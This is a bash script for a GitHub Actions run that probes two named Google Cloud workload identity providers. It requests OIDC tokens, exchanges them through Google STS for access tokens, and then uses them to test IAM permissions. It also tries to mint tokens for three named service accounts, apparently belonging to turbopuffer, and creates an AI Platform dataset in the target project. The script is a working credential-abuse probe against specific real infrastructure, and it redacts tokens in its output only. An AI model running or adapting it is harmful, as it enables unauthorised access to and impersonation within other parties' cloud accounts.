#!/usr/bin/env bash
set -uo pipefail
AUD1="//iam.googleapis.com/projects/559056160005/locations/global/workloadIdentityPools/github-actions/providers/github"
AUD2="//iam.googleapis.com/projects/701069410697/locations/global/workloadIdentityPools/github-actions/providers/tpuf-benchmark"
T=/tmp/probe; mkdir -p $T
redact(){ python3 -c 'import re,sys
raw=sys.stdin.read()
raw=re.sub(r"(\"(access_token|accessToken|id_token|refresh_token)\"\s*:\s*\")[^\"]{8,}", r"\1<redacted len>", raw)
print(raw[:3000])'; }
echo "repo=$GITHUB_REPOSITORY ref=$GITHUB_REF event=$GITHUB_EVENT_NAME run=$GITHUB_RUN_ID"
echo "idtoken_url_set=${ACTIONS_ID_TOKEN_REQUEST_URL:+yes}"
ACCEPTED=""
for item in "P559056160005|$AUD1|github" "P701069410697|$AUD2|tpuf-benchmark"; do
  IFS='|' read -r LBL AUD PNAME <<< "$item"
  PROJ=${LBL#P}
  echo "########## PROVIDER=$LBL aud=$AUD"
  ENC=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$AUD")
  HC=$(curl -sS -o $T/oidc.json -w '%{http_code}' -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=${ENC}")
  echo "oidc_request_http=$HC"
  JWT=$(python3 -c 'import json;print(json.load(open("/tmp/probe/oidc.json")).get("value",""))' 2>/dev/null || echo "")
  if [ -z "$JWT" ]; then echo "NO_JWT: $(head -c 300 $T/oidc.json)"; continue; fi
  echo "jwt_claims=$(printf '%s' "$JWT" | cut -d. -f2 | python3 -c 'import sys,base64,json
s=sys.stdin.read().strip(); s+="="*(-len(s)%4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(s)),sort_keys=True))')"
  echo "--- STS token-exchange ---"
  cat > $T/req.json <<EOF
{"audience":"$AUD","grantType":"urn:ietf:params:oauth:grant-type:token-exchange","requestedTokenType":"urn:ietf:params:oauth:token-type:access_token","scope":"https://www.googleapis.com/auth/cloud-platform","subjectTokenType":"urn:ietf:params:oauth:token-type:jwt","subjectToken":"$JWT"}
EOF
  SH=$(curl -sS -o $T/sts.json -w '%{http_code}' -X POST https://sts.googleapis.com/v1/token -H 'Content-Type: application/json' --data-binary @$T/req.json)
  echo "sts_http=$SH"
  echo "sts_body=$(redact < $T/sts.json)"
  AT=$(python3 -c 'import json;d=json.load(open("/tmp/probe/sts.json"));print(d.get("access_token") or d.get("accessToken") or "")' 2>/dev/null || echo "")
  if [ -z "$AT" ]; then continue; fi
  ACCEPTED="$ACCEPTED $LBL"
  echo "=== EXCHANGE OK for $LBL ==="
  echo "--- provider config read ---"
  curl -sS -w '\nHTTP=%{http_code}\n' -H "Authorization: Bearer $AT" "https://iam.googleapis.com/v1/projects/$PROJ/locations/global/workloadIdentityPools/github-actions/providers/$PNAME" > $T/prov.json 2>&1; cat $T/prov.json | head -c 2500; echo
  echo "--- testIamPermissions $PROJ ---"
  curl -sS -w '\nHTTP=%{http_code}\n' -X POST -H "Authorization: Bearer $AT" -H 'Content-Type: application/json' "https://cloudresourcemanager.googleapis.com/v1/projects/$PROJ:testIamPermissions" -d '{"permissions":["aiplatform.datasets.create","aiplatform.endpoints.create","storage.buckets.list","iam.serviceAccounts.get","resourcemanager.projects.get"]}' | head -c 1500; echo
  echo "--- generateAccessToken candidates ---"
  for SA in "${PROJ}-compute@developer.gserviceaccount.com" "github-actions@turbopuffer.iam.gserviceaccount.com" "gcp-test-tpuf-node@turbopuffer-byoc-testbed.iam.gserviceaccount.com"; do
    C=$(curl -sS -o $T/gat.json -w '%{http_code}' -X POST -H "Authorization: Bearer $AT" -H 'Content-Type: application/json' "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/${SA}:generateAccessToken" -d '{"scope":["https://www.googleapis.com/auth/cloud-platform"],"lifetime":"600s"}')
    echo "SA=$SA http=$C body=$(redact < $T/gat.json)"
  done
  echo "--- aiplatform dataset create $PROJ ---"
  C=$(curl -sS -o $T/ds.json -w '%{http_code}' -X POST -H "Authorization: Bearer $AT" -H 'Content-Type: application/json' "https://us-central1-aiplatform.googleapis.com/v1/projects/$PROJ/locations/us-central1/datasets" -d "{\"displayName\":\"oidc-probe-$GITHUB_RUN_ID\",\"metadataSchemaUri\":\"gs://google-cloud-aiplatform/schema/dataset/metadata/image_1.0.0.yaml\"}")
  echo "dataset_create_http=$C body=$(head -c 1500 $T/ds.json)"
  echo "--- aiplatform endpoints list $PROJ ---"
  C=$(curl -sS -o $T/ep.json -w '%{http_code}' -H "Authorization: Bearer $AT" "https://us-central1-aiplatform.googleapis.com/v1/projects/$PROJ/locations/us-central1/endpoints")
  echo "endpoints_list_http=$C body=$(head -c 800 $T/ep.json)"
done
echo "########## SUMMARY accepted_providers=[$ACCEPTED ]"
